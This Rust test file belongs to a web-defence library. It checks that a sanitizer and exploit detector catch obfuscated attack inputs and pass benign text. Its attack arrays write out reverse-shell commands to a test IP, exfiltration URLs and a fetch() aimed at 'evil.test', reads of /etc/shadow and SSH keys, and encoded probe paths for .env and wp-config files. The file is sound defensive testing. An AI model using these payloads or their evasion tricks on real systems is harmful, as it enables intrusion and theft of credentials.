use haldir_core::canary::{CanaryEngine, CanaryId, CanaryKind, KeyRing};
use haldir_core::canonical::{
    CanonicalError, MAX_PATH_BYTES, contains_encoded_or_raw_null, normalize_path,
    normalize_path_cow,
};
use haldir_core::decoys::{Archive, Step, Token, api_root, archive_made, internal_api};
use haldir_core::policy::{ConfigError, HaldirConfig};
use haldir_core::{
    Company, ExploitTrapKind, PassiveOnlySanitizer, ReaderKeys, Story,
    detect_exploit_with_source_iter, detect_high_confidence_exploit,
};

const TEST_ORIGIN: &str = "https://shop.example.it";

fn test_secret(seed: u8) -> [u8; 32] {
    let mut out = [0u8; 32];
    for (idx, byte) in out.iter_mut().enumerate() {
        *byte = seed.wrapping_add(idx as u8).wrapping_mul(37);
    }
    out
}

#[test]
fn core_01_lenient_html_numeric_whitespace_entities_do_not_fuse_commands() {
    let attacks = [
        "bash&#9;-i",
        "bash&#x09;-i",
        "bash&#09-i",
        "nc&#9;-e&#9;/bin/sh 198.51.100.1 4444",
        "python3&#x09;-c&#x09;'import socket'",
        "pwsh&#9;-enc&#9;SQBFAFgA",
        "socat&#9;tcp:198.51.100.1:4444&#9;exec:/bin/sh",
        "ok&#10;nc -e /bin/sh 198.51.100.1 4444",
        "ok&#13;bash -i",
    ];
    for payload in attacks {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "CORE-01: expected sanitizer to reject {payload:?}"
        );
    }

    for benign in [
        "hello&#9;world",
        "line1&#10;line2&#13;line3",
        "title &amp; subtitle",
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, TEST_ORIGIN).is_ok(),
            "CORE-01: unexpected FP on benign payload {benign:?}"
        );
    }
}

#[test]
fn core_02_space_prefixed_protocol_relative_userinfo_urls_are_rejected() {
    let attacks = [
        r#"<a href="// @evil.test/exfil">"#,
        r#"<a href="// x@evil.test/exfil">"#,
        r#"<form action="// @evil.test/exfil">"#,
        r#"<meta http-equiv="refresh" content="0;url=// @evil.test/exfil">"#,
        r#"<a href="// Author: ops@evil.test/exfil">"#,
        r#"{"u":"// @evil.test/exfil"}"#,
        r#"{"u":"// x@evil.test/exfil"}"#,
    ];
    for payload in attacks {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "CORE-02: expected sanitizer to reject {payload:?}"
        );
    }

    for benign in [
        "// comment",
        "// see README.md",
        "<script>// normal JS comment\nconst x = 1;</script>",
        r#"{"content":"// Author: ops@corp.example\n// License: MIT\n"}"#,
        r#"{"content":"// Maintainer: ops@corp.example\nconst a = 1;"}"#,
        r#"{"comment":"// normal JS comment"}"#,
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, TEST_ORIGIN).is_ok(),
            "CORE-02: unexpected FP on benign payload {benign:?}"
        );
    }
}

#[test]
fn core_03_zero_padded_octal_ipv4_hosts_are_rejected() {
    let attacks = [
        "//0000030614662001/exfil",
        "///0000030614662001/exfil",
        "http:0000030614662001/exfil",
        r#"<a href="https://shop.example.it @0000030614662001/exfil">"#,
        r#"<meta http-equiv="refresh" content="0;url=https://shop.example.it @0000030614662001/exfil">"#,
        "//000000017700000001/exfil",
    ];
    for payload in attacks {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "CORE-03: expected sanitizer to reject {payload:?}"
        );
    }

    for benign in ["//0000000000000", "//012345", "//000000123456"] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, TEST_ORIGIN).is_ok(),
            "CORE-03: unexpected FP on benign payload {benign:?}"
        );
    }
}

#[test]
fn core_04_encoded_query_mark_with_double_slash_or_backslash_dotdot_is_caught() {
    for path in [
        "/x%3f/..//.env",
        "/x%23/..//.git/config",
        "/x%3f/..//wp-config.php.bak",
        "/x%3f/..%2f%2f.env",
        "/x%3f/..%5c/.env",
        "/x%3f%5c../.env",
    ] {
        assert_eq!(
            detect_exploit_with_source_iter(path, std::iter::empty()),
            Some((ExploitTrapKind::SecretFileProbe, false)),
            "CORE-04: expected SecretFileProbe for {path:?}"
        );
    }

    for path in [
        "/x%3f/..//adminer.php",
        "/x%3f/..//actuator/env",
        "/x%3f/..%5c/adminer.php",
        "/x%3f/..%5c/actuator/env",
    ] {
        assert_eq!(
            detect_exploit_with_source_iter(path, std::iter::empty()),
            Some((ExploitTrapKind::WebshellProbe, false)),
            "CORE-04: expected WebshellProbe for {path:?}"
        );
    }

    assert_eq!(
        detect_exploit_with_source_iter(
            "/redirect/https%3A%2F%2Fexample.com%2Fget%3Ffile%3Dreport.sql",
            std::iter::empty(),
        ),
        None,
        "CORE-04: benign redirect URL must stay clean"
    );
}

#[test]
fn core_05_nested_percent_encoded_null_bytes_caught_within_max_decode_passes() {
    let overlong_nested = format!("/{}/%25%32%3500", "a".repeat(MAX_PATH_BYTES + 256));
    let overlong_deep = format!(
        "/{}/%25%32%35%25%33%30%25%33%30",
        "a".repeat(MAX_PATH_BYTES + 256)
    );

    for null_path in [
        "/%ZZ/%25%32%3500",
        "/%ZZ/%252%3500",
        "/%ZZ/%2525%2530%2530",
        "/%ZZ/%25%32%35%25%33%30%25%33%30",
        "/%25%32%3500",
        "/%252%3500",
        "/%2525%2530%2530",
        overlong_nested.as_str(),
        overlong_deep.as_str(),
    ] {
        assert!(
            contains_encoded_or_raw_null(null_path),
            "CORE-05: contains_encoded_or_raw_null missed {null_path:?}"
        );
        assert_eq!(
            normalize_path(null_path),
            Err(CanonicalError::NullByte),
            "CORE-05: normalize_path missed {null_path:?}"
        );
        assert_eq!(
            normalize_path_cow(null_path),
            Err(CanonicalError::NullByte),
            "CORE-05: normalize_path_cow missed {null_path:?}"
        );
    }

    // 6-layer `%25` encoding does not reach NUL within MAX_DECODE_PASSES = 5.
    assert!(!contains_encoded_or_raw_null("/%252525252500"));
    assert!(!contains_encoded_or_raw_null("/%25%30"));
    assert!(!contains_encoded_or_raw_null("/%25300"));
    assert!(!contains_encoded_or_raw_null("/%25%ZZ00"));
}

#[test]
fn core_06_rotated_key_canary_verifies_even_on_12_bit_mask_collision() {
    let v1 = test_secret(11);
    let v2 = test_secret(22);
    let engine_v1 = CanaryEngine::new(KeyRing::new(1, v1, Vec::new()), Vec::new());
    let engine_v2_only = CanaryEngine::new(KeyRing::new(2, v2, Vec::new()), Vec::new());
    let engine_rotated = CanaryEngine::new(KeyRing::new(2, v2, vec![(1, v1)]), Vec::new());

    // Mint 20_000 tokens under v1 (~5 expected 12-bit mask collisions against active v2).
    // Every single one MUST verify under `engine_rotated`, and none under `engine_v2_only`.
    let mut collisions_verified = 0usize;
    for seq in 0u64..20_000 {
        let id = CanaryId(seq.to_le_bytes());
        let token = engine_v1.mint_stateless(CanaryKind::BearerToken, id, "tenant-rot");
        assert_eq!(
            engine_rotated.verify_stateless(CanaryKind::BearerToken, &token, "tenant-rot"),
            Some(id),
            "CORE-06: rotated-key token seq={seq} failed verification on active v2 + previous v1"
        );
        assert_eq!(
            engine_v2_only.verify_stateless(CanaryKind::BearerToken, &token, "tenant-rot"),
            None
        );
        // Detect if the v1 token's outer mask also collided with v2's 12-bit mask check.
        if token_collides_with_v2_mask(&token, 2, &v2) {
            collisions_verified += 1;
        }
    }
    assert!(
        collisions_verified > 0,
        "CORE-06: test must exercise at least one deterministic 12-bit mask collision"
    );
}

fn token_collides_with_v2_mask(token: &str, version: u8, secret: &[u8; 32]) -> bool {
    use base64::Engine as _;
    use base64::engine::general_purpose::URL_SAFE_NO_PAD;

    const ALPHABET: &[u8; 64] =
        b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    const SPARE: u8 = 0x0f;

    let bytes = token.as_bytes();
    let Some(&last_b) = bytes.last() else { return false };
    let Some(last) = ALPHABET.iter().position(|&c| c == last_b).map(|p| p as u8) else {
        return false;
    };
    let mut whole = [0u8; 34];
    whole.copy_from_slice(bytes);
    whole[33] = ALPHABET[usize::from(last & !SPARE)];
    let Ok(raw) = URL_SAFE_NO_PAD.decode(whole) else { return false };
    if raw.len() != 25 {
        return false;
    }
    let first = raw[0];
    let mac = &raw[9..25];
    let digest = blake3::Hasher::new_keyed(secret)
        .update(b"token mask\0")
        .update(mac)
        .finalize();
    let found = first ^ digest.as_bytes()[0];
    let spare = digest.as_bytes()[9] & SPARE;
    found == version && spare == (last & SPARE)
}

#[test]
fn core_07_es6_unicode_escapes_pipe_entities_and_shell_quote_splicing_are_blocked() {
    let attacks = [
        r#"fetch("https\u{3a}\u{2f}\u{2f}evil.test/exfil")"#,
        r#"fetch("\u{2f}\u{2f}evil.test/exfil")"#,
        r#"fetch("https\u{00003a}\u{002f}\u{2f}evil.test/exfil")"#,
        "env &vert; base64",
        "env &verbar; base64",
        "bash -'i'",
        "nc -'e' /bin/sh 198.51.100.1 4444",
        "b''ash -i",
        r#"b""ash -i"#,
        r#"n'c' -'e' /bin/sh"#,
        r#""b''ash" "-'i'""#,
        r#"p'y'thon3 -'c' 'import socket'"#,
        "n''cat 198.51.100.1 4444",
        "en''v | base64",
    ];
    for payload in attacks {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "CORE-07: expected sanitizer to reject {payload:?}"
        );
    }

    for benign in [
        "it's fine; don't worry about staging cache",
        r#"<div class="publish" title="Shop's items">Shop &vert; Home</div>"#,
        r#"const text = "hello \u{20}";"#,
        r#"<a href="/products" data-label="O'Brien's">Catalog</a>"#,
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, TEST_ORIGIN).is_ok(),
            "CORE-07: unexpected FP on benign payload {benign:?}"
        );
    }
}

#[test]
fn core_08_file_browser_exempts_forge_views_without_exempting_wx_cms_roots() {
    for benign_forge in [
        "/acme/shop/blob/main/wp-config.php.bak",
        "/remote.php/dav/files/alice/app/wp-config.php.bak",
        "/acme/shop/blob/main/config.php.dist",
        "/acme/shop/blob/main/phpinfo.php",
        "/acme/storage/blob/main/.env",
    ] {
        assert_eq!(
            detect_high_confidence_exploit(benign_forge, &[]),
            None,
            "CORE-08: forge/file-browser path must not be banned: {benign_forge:?}"
        );
    }

    for wx_webshell in [
        "/wp-content/uploads/blob/main/shell.php",
        "/blog/wp-content/uploads/blob/main/shell.php",
        "/wp-includes/js/blob/main/shell.php",
        "/wp-admin/css/blob/main/shell.php",
        "/uploads/2026/blob/main/shell.php",
        "/storage/logs/blob/main/shell.php",
        "/media/2026/blob/main/phpinfo.php",
        "/tmp/x/blob/main/phpinfo.php",
        "/cache/x/blob/main/phpinfo.php",
        "/sites/default/files/blob/main/phpinfo.php",
    ] {
        assert_eq!(
            detect_high_confidence_exploit(wx_webshell, &[]),
            Some(ExploitTrapKind::WebshellProbe),
            "CORE-08: W^X/CMS root must still trigger WebshellProbe: {wx_webshell:?}"
        );
    }

    for wx_secret in [
        "/wp-content/uploads/blob/main/.env",
        "/sites/default/files/blob/main/.env",
        "/tmp/x/blob/main/wp-config.php.bak",
    ] {
        assert_eq!(
            detect_high_confidence_exploit(wx_secret, &[]),
            Some(ExploitTrapKind::SecretFileProbe),
            "CORE-08: W^X/CMS root must still trigger SecretFileProbe: {wx_secret:?}"
        );
    }
}

#[test]
fn core_09_small_archive_len_does_not_underflow_in_decoy_chain() {
    let secret = test_secret(9);
    let company = Company::of(&secret);
    let engine = CanaryEngine::new(KeyRing::new(1, test_secret(10), Vec::new()), Vec::new());
    let keys = ReaderKeys::of(&engine, &secret, [203, 0, 113, 1].into());
    let now_ms = 1_803_892_662_000;
    let story = Story {
        company: &company,
        keys: &keys,
        now_ms,
        origin: TEST_ORIGIN,
    };
    let made = archive_made(&company, now_ms);
    let root = api_root(&company);
    let list_path = format!(
        "{root}/{}",
        company.choose("export noun", ["backups", "exports", "dumps", "snapshots", "archives"])
    );

    for small_len in [0usize, 1, 15, 16, 64, 128] {
        let archive = Archive {
            name: "tiny.sql.enc",
            len: small_len,
            made,
        };
        let answer = internal_api(&list_path, Token::Planted, archive, &story)
            .expect("CORE-09: internal_api must answer");
        assert_eq!(answer.step, Step::Listed);
        assert_eq!(answer.status, 200);
        let parsed: serde_json::Value =
            serde_json::from_str(answer.body.as_str()).expect("valid JSON response");
        assert!(!parsed.is_null());
    }
}

#[test]
fn tet_11_tetragon_canary_path_prefixes_require_non_root_absolute_paths() {
    for valid_toml in [
        "",
        "[tetragon]\ncanary_path_prefixes = []\n",
        "[tetragon]\ncanary_path_prefixes = [\"/etc/haldir-canary\", \"/srv/haldir-canary/\"]\n",
        "[tetragon]\ncanary_path_prefixes = [\"/opt/a/../canary\"]\n",
    ] {
        assert!(
            HaldirConfig::from_toml(valid_toml).is_ok(),
            "TET-11: expected valid config to pass: {valid_toml:?}"
        );
    }

    for invalid_prefix in ["", ".", "./", "..", "../", "a/..", "etc/canary", "/", "///", "/.", "/..", "/a/.."] {
        let toml = format!("[tetragon]\ncanary_path_prefixes = [{invalid_prefix:?}]\n");
        let err = HaldirConfig::from_toml(&toml)
            .expect_err(&format!("TET-11: expected invalid prefix {invalid_prefix:?} to fail closed"));
        assert!(
            matches!(
                err,
                ConfigError::InvalidValue {
                    field: "tetragon.canary_path_prefixes",
                    ..
                }
            ),
            "TET-11: unexpected error for {invalid_prefix:?}: {err:?}"
        );
    }
}

#[test]
fn core_07_cross_token_shell_quote_splicing_in_command_segments_is_blocked() {
    let attacks = [
        "python3 -c 'import s'ocket",
        r#"python3 -c 'import s'"ocket""#,
        "bash -c 'exec 5<>/dev/t'cp/198.51.100.1/4444",
        "bash -c 'cat /etc/s'hadow",
        "sh -c 'bash -'i",
    ];
    for payload in attacks {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "CORE-07 (polish): expected sanitizer to reject cross-token quote splice {payload:?}"
        );
    }

    for benign in [
        r#"<div class="card">It's ready</div>"#,
        r#"<p data-note="O'Brien">It's fine and don't worry</p>"#,
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, TEST_ORIGIN).is_ok(),
            "CORE-07 (polish): unexpected FP on benign HTML/contraction {benign:?}"
        );
    }
}

#[test]
fn core_02_json_source_comment_rejects_newline_and_path_smuggling() {
    let attacks = [
        r#"{"u":"// a b@evil.test\n/exfil"}"#,
        "{\"u\":\"// a\n b@evil.test/exfil\"}",
        "{\"u\":\"// a b@evil\n.test/exfil\"}",
        r#"location = ok ? "/" : "// x @evil.test\n/exfil""#,
        r#"{"u":"// a b@evil.test\r\n/exfil"}"#,
        r#"{"u":"// a b@evil.test\n?q=1"}"#,
        r#"{"u":"// a b@evil.test\n#frag"}"#,
        r#"{"u":"// a b@evil.test\n"}"#,
    ];
    for payload in attacks {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "CORE-02 (polish): expected sanitizer to reject {payload:?}"
        );
    }

    for benign in [
        r#"{"content":"// Author: ops@corp.example\n// License: MIT\n"}"#,
        r#"{"content":"// Maintainer: ops@corp.example\nconst a = 1;"}"#,
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, TEST_ORIGIN).is_ok(),
            "CORE-02 (polish): unexpected FP on legitimate JSON comment {benign:?}"
        );
    }
}

#[test]
fn core_08_file_browser_exemption_voided_by_backslash_dot_segments() {
    for secret_path in [
        "/remote.php/..%5c/.env",
        "/a/b/blob/main/..%5c/.env",
        "/a/b/blob/main/..%5c/wp-config.php.bak",
    ] {
        assert_eq!(
            detect_high_confidence_exploit(secret_path, &[]),
            Some(ExploitTrapKind::SecretFileProbe),
            "CORE-08 (polish): expected SecretFileProbe for {secret_path:?}"
        );
    }

    for webshell_path in [
        "/a/b/blob/main/..%5c/adminer.php",
        "/a/b/blob/main/..%5c/actuator/env",
    ] {
        assert_eq!(
            detect_high_confidence_exploit(webshell_path, &[]),
            Some(ExploitTrapKind::WebshellProbe),
            "CORE-08 (polish): expected WebshellProbe for {webshell_path:?}"
        );
    }

    for benign in [
        "/remote.php/dav/files/alice/.env",
        "/a/b/blob/main/.env",
    ] {
        assert_eq!(
            detect_high_confidence_exploit(benign, &[]),
            None,
            "CORE-08 (polish): benign file-browser path must stay exempt: {benign:?}"
        );
    }
}

#[test]
fn core_07_html5_verticalline_and_underbar_entities_are_blocked() {
    let attacks = [
        "env &VerticalLine; base64",
        "cat id&UnderBar;rsa",
        "echo $OPENAI&UnderBar;API&UnderBar;KEY",
    ];
    for payload in attacks {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "CORE-07 (polish): expected sanitizer to reject HTML5 entity payload {payload:?}"
        );
    }

    assert!(
        PassiveOnlySanitizer::sanitize("Shop &VerticalLine; Catalog &UnderBar; Archive", TEST_ORIGIN)
            .is_ok(),
        "CORE-07 (polish): benign HTML5 entity prose must remain accepted"
    );
}
